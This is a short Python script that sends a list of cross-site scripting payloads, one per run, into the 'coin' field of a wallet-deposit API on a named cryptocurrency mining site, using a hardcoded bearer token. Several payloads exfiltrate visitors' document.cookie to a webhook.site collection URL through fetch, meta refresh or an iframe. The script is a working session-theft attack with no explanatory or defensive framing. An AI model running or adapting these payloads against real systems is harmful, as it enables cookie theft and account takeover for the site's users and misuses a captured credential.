TOKEN="eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1aWQiOiI4OTkiLCJlbWFpbCI6ImNvZGV4MTc5ODM5MzMwMkBtYWlsaW5hdG9yLmNvbSIsImV4cCI6MTc5ODk5ODEwNCwiaWF0IjoxNzk4MzkzMzA0fQ==.4549053157344709fe9a0b13de2773d811b0796419d1cdbd400116770778223e"
import requests, os, json
BASE='https://mining.aipopo.click/api'
HOOK='https://webhook.site/e4fade07-5cf6-41e3-afba-a418ca092d3e'
P=[
'<img src=x onerror=alert(1)>',
'<img src=x onerror=alert`1`>',
'<img src=x onerror=&#97;lert(1)>',
'<img src=x onerror=&#x61;lert(1)>',
'<img src=x onpointerenter=alert(1)>',
'<body onpageshow=alert(1)>',
'<svg/onload=alert(1)>',
"<svg/onload=fetch('"+HOOK+"/?c='%2Bdocument.cookie)>",
"<img/src=x/onerror=fetch('"+HOOK+"/?c='%2BencodeURIComponent(document.cookie))>",
'<script>document.body.dataset.x=1</script>',
"<meta http-equiv=refresh content='0;url="+HOOK+"/?c=x'>",
"<iframe srcdoc='<script>fetch(\""+HOOK+"/?c=\"+document.cookie)</script>'>"
]
i=int(os.environ['IDX']); p=P[i]; print('IDX',i,'PAYLOAD',p,flush=True)
r=requests.post(BASE+'/wallet/deposit',json={'coin':p,'amount':'0.001'},headers={'Authorization':'Bearer '+TOKEN},timeout=20)
print('RESULT',i,r.status_code,len(r.content),r.headers.get('content-type',''),r.text[:250].replace('\n',' '),flush=True)